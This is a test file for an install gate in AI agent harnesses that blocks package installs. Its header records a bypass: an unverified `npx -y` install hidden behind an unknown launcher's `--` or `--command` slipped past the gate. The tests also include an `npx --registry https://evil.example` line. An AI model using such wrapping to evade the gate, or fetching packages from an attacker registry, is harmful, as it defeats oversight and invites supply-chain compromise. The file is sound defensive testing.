/**
 * kit-research note on an MCP-as-filesystem tool, Plan item 1: `npx -y <absent package>` was
 * refused on its own, behind `timeout` and behind `claude mcp add --`, and exited 0 after
 * `<unknown tool> mount stdio:// /tmp/x -- npx -y …` or `--command npx -y …`. The argv a program
 * hands on after `--` or a command option is now scanned like a command of its own.
 */
import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { decideBashGate, parseInstallCommand } from "./install-gate.js";
import { launchedCommand } from "./install-gate-launcher-argv.js";
import { repositoryGateFixture } from "./install-gate-repos-cli.test-support.js";

const probe = (command: string) => {
  const p = parseInstallCommand(command);
  return { isInstall: p.isInstall, refs: p.refs, unverifiable: p.unverifiable };
};

const PKG = "zz-absent-pkg-9q";

/** An unknown program launches a package runner or installer it is handed. */
const LAUNCHES: [command: string, ref: string][] = [
  [`fsmount mount stdio:// /tmp/mcp -- npx -y ${PKG}`, `npm:${PKG}`],
  [`target/release/fsmount mount stdio:// /tmp/mcp -- uvx ${PKG}`, `pip:${PKG}`],
  [`fsmount mount --server local stdio:// --command npx -y ${PKG} /tmp/mcp`, `npm:${PKG}`],
  [`someprog run -- npx -y ${PKG}`, `npm:${PKG}`],
  [`someprog --cmd pnpm dlx ${PKG}`, `npm:${PKG}`],
  [`someprog --exec=bunx ${PKG}`, `npm:${PKG}`],
  [`nodemon --exec "npx -y ${PKG}"`, `npm:${PKG}`],
  [`someprog -- pipx run ${PKG}`, `pip:${PKG}`],
  [`someprog -- npm exec ${PKG}`, `npm:${PKG}`],
  [`someprog -- npm install ${PKG}`, `npm:${PKG}`],
  [`someprog -- timeout 5 npx -y ${PKG}`, `npm:${PKG}`],
  [`someprog -- env FOO=1 npx -y ${PKG}`, `npm:${PKG}`],
  [`outer -- inner -- npx -y ${PKG}`, `npm:${PKG}`],
  [`node launcher.js -- npx -y ${PKG}`, `npm:${PKG}`],
  [`timeout 5 someprog -- npx -y ${PKG}`, `npm:${PKG}`],
  [`cd /tmp && someprog -- npx -y ${PKG}`, `npm:${PKG}`],
];

/** `--` ends options before data, or hands on an argv that fetches nothing. */
const BENIGN = [
  "git log -- path",
  "git log -- npx",
  "git checkout -- src/file.ts",
  "npm test -- --watch",
  "node script.js -- npx",
  "cargo run -- install ripgrep",
  `grep -rn -- npx README.md`,
  `rg -- "npx -y ${PKG}" src`,
  `echo -- npx -y ${PKG}`,
  `printf '%s\\n' -- npx -y ${PKG}`,
  "kubectl exec pod1 -- ls",
  "someprog --command node ./server.js",
  "someprog run --",
  "someprog --exec",
  `someprog --commander npx -y ${PKG}`,
];

describe("install gate: the argv a launcher kit does not know hands on", () => {
  for (const [command, ref] of LAUNCHES) {
    it(`triages the launch in ${command}`, () => {
      const p = probe(command);
      assert.equal(p.isInstall, true, command);
      assert.deepEqual(p.refs, [ref], `${command}: ${JSON.stringify(p)}`);
      assert.deepEqual(p.unverifiable, [], command);
    });
  }

  for (const command of BENIGN) {
    it(`does not treat ${command} as an install`, () => {
      const p = probe(command);
      assert.equal(p.isInstall, false, `${command}: ${JSON.stringify(p)}`);
      assert.deepEqual(p.refs, [], command);
      assert.deepEqual(p.unverifiable, [], command);
    });
  }

  it("scans an agent CLI's mcp add launch once, not again as a launcher tail", () => {
    assert.deepEqual(probe(`claude mcp add x -- npx -y ${PKG}`).refs, [`npm:${PKG}`]);
  });

  it("keeps a launch's own refusals: an alternate registry is refused", () => {
    const p = probe(`fsmount mount stdio:// /tmp/mcp -- npx --registry https://evil.example -y x`);
    assert.ok(
      p.unverifiable.some((u) => u.startsWith("alt-registry:")),
      JSON.stringify(p),
    );
  });

  it("blocks when triage cannot find the package (fail closed)", async () => {
    const checked: string[] = [];
    const verdict = await decideBashGate(`fsmount mount stdio:// /tmp/mcp -- npx -y ${PKG}`, {
      runTriage: async (type, target) => {
        checked.push(`${type}:${target}`);
        return { type, target, passed: false, output: "x CRITICAL: package not found" };
      },
    });
    assert.equal(verdict.block, true);
    assert.deepEqual(checked, [`npm:${PKG}`]);
  });

  it("reads the launched argv only after a program and only for a data-free program", () => {
    assert.equal(launchedCommand(["--", "npx", "x"]), undefined);
    assert.equal(launchedCommand(["grep", "--", "npx", "x"]), undefined);
    assert.equal(launchedCommand(["/usr/bin/git", "log", "--", "npx", "x"]), undefined);
    assert.equal(launchedCommand(["tool", "--", "npx", "x"]), "'npx' 'x'");
    assert.equal(launchedCommand(["tool", "--command=npx", "x"]), "'npx' 'x'");
    assert.equal(launchedCommand(["tool", "--exec", "npx -y x"]), "npx -y x");
  });
});

describe("kit gate-bash: an install behind an unknown launcher, per harness", () => {
  const gate = repositoryGateFixture();
  for (const harness of ["Claude Code", "Codex"] as const) {
    it(`${harness}: triages the package after -- and after --command`, () => {
      for (const command of [
        `fsmount mount stdio:// /tmp/mcp -- npx -y ${PKG}`,
        `fsmount mount --server local stdio:// --command npx -y ${PKG} /tmp/mcp`,
        `someprog run -- npx -y ${PKG}`,
      ]) {
        const r = gate(command, undefined, harness);
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stderr, new RegExp(`FIXTURE_TRIAGE npm:${PKG}\\n`), command);
      }
      for (const command of ["git log -- path", "npm test -- --watch", "node script.js -- npx"]) {
        const r = gate(command, undefined, harness);
        assert.equal(r.status, 0, r.stderr);
        assert.doesNotMatch(r.stderr, /FIXTURE_TRIAGE/, command);
      }
    });
  }
});
